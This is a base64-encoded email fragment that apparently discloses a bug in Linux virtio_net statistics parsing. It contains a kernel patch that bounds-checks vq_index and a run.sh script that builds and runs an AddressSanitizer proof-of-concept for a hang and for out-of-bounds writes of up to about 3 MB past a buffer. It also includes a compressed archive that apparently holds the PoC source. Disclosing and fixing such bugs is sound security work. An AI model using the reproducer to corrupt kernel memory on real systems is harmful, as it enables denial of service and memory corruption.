REVWSUNFX1NUQVRTIHN1cHBvcnQgKHY2LjEwKSB0aGUKZGV2aWNlIHJlcGx5IGhhcyBiZWVuIHBh
cnNlZCB3aXRob3V0IGNyb3NzLWNoZWNraW5nIGl0IGFnYWluc3QgdGhlCnJlcXVlc3QsIHdoaWxl
IHRoZSBzYW1lIGRyaXZlciBjYXJlZnVsbHkgdmFsaWRhdGVzIG90aGVyIGRldmljZQpzdXBwbGll
ZCBkYXRhIChyeCBidWZmZXIgbGVuZ3RoLCBudW1fYnVmZmVycywgLi4uKS4KClNpZ25lZC1vZmYt
Ynk6IFF1eW5oIEFuaCBxdXluaGFuaGhoNzVAZ21haWwuY29tCi0tLQogZHJpdmVycy9uZXQvdmly
dGlvX25ldC5jIHwgMTUgKysrKysrKysrKysrKysrCiAxIGZpbGUgY2hhbmdlZCwgMTUgaW5zZXJ0
aW9ucygrKQoKZGlmZiAtLWdpdCBhL2RyaXZlcnMvbmV0L3ZpcnRpb19uZXQuYyBiL2RyaXZlcnMv
bmV0L3ZpcnRpb19uZXQuYwppbmRleCAzMjJkN2ZhLi4wNjUzNTlkIDEwMDY0NAotLS0gYS9kcml2
ZXJzL25ldC92aXJ0aW9fbmV0LmMKKysrIGIvZHJpdmVycy9uZXQvdmlydGlvX25ldC5jCkBAIC01
MDM3LDYgKzUwMzcsMjEgQEAgc3RhdGljIGludCBfX3ZpcnRuZXRfZ2V0X2h3X3N0YXRzKHN0cnVj
dCB2aXJ0bmV0X2luZm8gKnZpLAogCQkJYnJlYWs7CiAKIAkJcWlkID0gbGUxNl90b19jcHUoaGRy
LT52cV9pbmRleCk7CisKKwkJLyogSWdub3JlIHJlY29yZHMgZm9yIHZxcyB3ZSBkaWQgbm90IGFz
ayBzdGF0aXN0aWNzIGZvci4KKwkJICogdnFfdHlwZSgpIG1hcHMgZXZlcnkgZXZlbiBxaWQgdG8g
YW4gUlggcXVldWUgYW5kIGV2ZXJ5CisJCSAqIG9kZCBxaWQgdG8gYSBUWCBxdWV1ZSB3aXRob3V0
IGFueSBib3VuZCBieQorCQkgKiBjdXJyX3F1ZXVlX3BhaXJzLCBhbmQgdmlydG5ldF9maWxsX3N0
YXRzKCkgdGhlbiB1c2VzCisJCSAqIHFpZCAvIDIgYXMgdGhlIHF1ZXVlIHNsb3QsIHNvIGFuIHVu
dmFsaWRhdGVkIHZxX2luZGV4CisJCSAqIHdyaXRlcyBkZXZpY2UtY29udHJvbGxlZCB2YWx1ZXMg
cGFzdCB0aGUgZW5kIG9mIHRoZQorCQkgKiBvdXRwdXQgYnVmZmVyICh3aGljaCBpcyBzaXplZCBm
cm9tIHRoZSByZXF1ZXN0ZWQKKwkJICogc3RhdGlzdGljcykuCisJCSAqLworCQlpZiAocWlkID49
IHZpLT5jdXJyX3F1ZXVlX3BhaXJzICogMiAmJgorCQkgICAgIShjdHgtPmJpdG1hcFtWSVJUTkVU
X1FfVFlQRV9DUV0gJiYKKwkJICAgICAgcWlkID09IHZpLT5tYXhfcXVldWVfcGFpcnMgKiAyKSkK
KwkJCWJyZWFrOworCiAJCXZpcnRuZXRfZmlsbF9zdGF0cyh2aSwgcWlkLCBjdHgsIHAsIGZhbHNl
LCBoZHItPnR5cGUpOwogCX0KIAotLSAKMi40Ny4zCgo=
--000000000000b68c980663483555
Content-Type: text/x-sh; charset="UTF-8"; name="run.sh"
Content-Disposition: attachment; filename="run.sh"
Content-Transfer-Encoding: base64
Content-ID: <f_mxztpbbs0>
X-Attachment-Id: f_mxztpbbs0

IyEvYmluL2Jhc2gKIyBydW4uc2gg4oCUIGJ1aWxkIGFuZCBydW4gdGhlIHJlcHJvZHVjZXIsIGNh
cHR1cmUgZXZlcnkgcmVzdWx0CiMgVXNhZ2U6IGJhc2ggcnVuLnNoIFtvdXRwdXRfbG9nXQpzZXQg
LXUKY2QgIiQoZGlybmFtZSAiJDAiKSIKT1VUPSIkezE6LXBvYy1vdXRwdXQudHh0fSIKOiA+ICIk
T1VUIgoKc2VjdGlvbigpIHsgZWNobyAtZSAiXG4tLS0tLS0tLS0tLS0tLS0tLSAkKiAtLS0tLS0t
LS0tLS0tLS0tLSIgfCB0ZWUgLWEgIiRPVVQiOyB9CnJ1bigpICAgICB7ICIkQCIgMj4mMSB8IHRl
ZSAtYSAiJE9VVCI7IHJldHVybiAiJHtQSVBFU1RBVFVTWzBdfSI7IH0KCmVjaG8gIlskKGRhdGUg
LXUgJyslWS0lbS0lZCAlSDolTTolUyBVVEMnKV0gaG9zdDogJCh1bmFtZSAtcikgJChnY2MgLS12
ZXJzaW9uIHwgaGVhZCAtMSkiID4+ICIkT1VUIgoKc2VjdGlvbiAiQlVJTEQgKGdjYyAtZnNhbml0
aXplPWFkZHJlc3MgLWcgLU8wKSIKZ2NjIC1mc2FuaXRpemU9YWRkcmVzcyAtZyAtTzAgLW8gcG9j
IHBvYy12aXJ0aW8tbmV0LXN0YXRzLmMgMj4mMSB8IHRlZSAtYSAiJE9VVCIgfHwgZXhpdCAxCmVj
aG8gImJ1aWxkIE9LOiAkKGxzIC1sYSBwb2MgfCBhd2sgJ3twcmludCAkNSIgYnl0ZXMifScpIiB8
IHRlZSAtYSAiJE9VVCIKCnNlY3Rpb24gIkNBU0UgMCAoc2FuaXR5KTogd2VsbC1mb3JtZWQgZGV2
aWNlIHJlcGx5IC0+IHBhcnNlcywgYWxsIHdyaXRlcyBpbiBib3VuZHMiCkFTQU5fT1BUSU9OUz1k
ZXRlY3RfbGVha3M9MCBydW4gLi9wb2MgYmVuaWduCgpzZWN0aW9uICJDQVNFIDE6IHJlcGx5IHJl
Y29yZCB3aXRoIHNpemUgPT0gMCAtPiBwYXJzZSBsb29wIG5ldmVyIHRlcm1pbmF0ZXMiCnJ1biB0
aW1lb3V0IDggZW52IEFTQU5fT1BUSU9OUz1kZXRlY3RfbGVha3M9MCAuL3BvYyBkb3MKcmM9JD8K
aWYgWyAkcmMgLWVxIDQyIF0gfHwgWyAkcmMgLWVxIDEyNCBdOyB0aGVuCiAgICBlY2hvICJSRVNV
TFQ6IGluZmluaXRlIGxvb3AgcmVwcm9kdWNlZCAoZXhpdCAkcmMgPSBraWxsZWQgd2hpbGUgc3Bp
bm5pbmcpIiB8IHRlZSAtYSAiJE9VVCIKZWxzZQogICAgZWNobyAiUkVTVUxUOiBVTkVYUEVDVEVE
IGV4aXQgJHJjIiB8IHRlZSAtYSAiJE9VVCIKZmkKCnNlY3Rpb24gIkNBU0UgMjogcmVwbHkgcmVj
b3JkIHdpdGggdnFfaW5kZXggb3V0IG9mIHJhbmdlIC0+IE9PQiBXUklURSBqdXN0IHBhc3QgdGhl
IGJ1ZmZlciIKQVNBTl9PUFRJT05TPWRldGVjdF9sZWFrcz0wIHJ1biAuL3BvYyBvb2IKCnNlY3Rp
b24gIkNBU0UgMzogdnFfaW5kZXggPSAweGZmZmUgLT4gT09CIFdSSVRFIH4zIE1CIHBhc3QgdGhl
IGJ1ZmZlciAobWF4IHJlYWNoKSIKQVNBTl9PUFRJT05TPWRldGVjdF9sZWFrcz0wIHJ1biAuL3Bv
YyBvb2ItbWF4CgpzZWN0aW9uICJDQVNFIDQ6IHRoZSBzYW1lIHRocmVlIHJlcGxpZXMgYWdhaW5z
dCB0aGUgcGF0Y2hlZCBwYXJzZSBsb29wIgpBU0FOX09QVElPTlM9ZGV0ZWN0X2xlYWtzPTAgcnVu
IC4vcG9jIGZpeGVkCgpzZWN0aW9uICJET05FIgpncmVwIC1jICJFUlJPUjogQWRkcmVzc1Nhbml0
aXplciIgIiRPVVQiIHwgc2VkICdzL14vQWRkcmVzc1Nhbml0aXplciBlcnJvcnMgaW4gbG9nOiAv
JyB8IHRlZSAtYSAiJE9VVCIK
--000000000000b68c980663483555
Content-Type: application/octet-stream; name="poc.rar"
Content-Disposition: attachment; filename="poc.rar"
Content-Transfer-Encoding: base64
Content-ID: <f_mxztpbdq3>
X-Attachment-Id: f_mxztpbdq3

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
